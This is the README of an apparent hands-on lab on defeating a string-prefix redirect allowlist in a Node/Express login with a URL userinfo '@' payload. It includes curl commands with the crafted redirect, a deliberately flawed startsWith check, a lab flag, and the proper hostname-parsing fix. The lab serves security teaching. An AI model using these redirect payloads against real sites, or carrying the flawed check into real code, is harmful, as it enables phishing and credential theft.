# Open Redirect — Hard (URL Userinfo `@` Bypass)

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Difficulty:** Hard — a real allowlist, defeated by string matching instead of URL parsing

## Real-World Context

A well-documented, still-current bypass technique cited directly in bug bounty methodology write-ups: "If the server checks `startsWith('https://target.com')`, use `https://target.com.attacker.com`" — or, as this lab demonstrates, the closely related `@` userinfo trick. Both exploit the same root cause: checking a URL with plain string operations instead of parsing it properly.

## Objective

The protocol-relative trick is fixed. This version allows absolute URLs, but only ones starting with the trusted app's own domain string (`http://trusted-app.local`). Get redirected to the external site anyway.

Flag: `FLAG{open_redirect_hard_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 8903
```
```bash
python3 external-site.py 9503
```
Visit: `http://localhost:8903/login`

## Tools to Use

- **Burp Suite Repeater** — craft the `next` value manually; Repeater won't "helpfully" re-encode or reject unusual URL syntax the way a browser address bar might.
- **curl** with `-L` — actually follow the redirect to prove where it really connects, not just what the `Location` header says.

## Hints

1. Confirm the trusted-prefix check is real: `next=http://trusted-app.local` alone gets accepted and redirects locally (to nowhere useful, but not rejected).
2. A URL can contain a `username:password@` section before the actual host. Everything before the `@` is credentials, not the destination.
3. Craft a URL that STARTS with the trusted string, followed by `@`, followed by the attacker's real host.

## Curl Hints

```bash
curl -i -X POST http://localhost:8903/login \
  --data-urlencode "next=http://trusted-app.local@localhost:9503/" \
  -d "username=jdoe&password=letmein"
# Location header shows the full crafted URL — now prove where it ACTUALLY goes:

curl -L "http://trusted-app.local@localhost:9503/"
# curl (like a real browser) connects to localhost:9503 — "trusted-app.local" was never a host at all
```

## What's Actually Happening

```js
} else if (next.startsWith(TRUSTED_PREFIX)) {
  target = next; // 🚨 string prefix match, not URL parsing
}
```
`http://trusted-app.local@attacker.com/` genuinely starts with `http://trusted-app.local` as a string — but per URL syntax, everything before an `@` in the authority section is userinfo (like a username), not the host. Browsers (and curl) connect to whatever comes after the `@`. Real fix: parse the candidate URL properly (`new URL(next).hostname`) and compare the actual parsed hostname against an exact allowlist — never do security-relevant checks with `startsWith`/`includes` on a raw URL string.
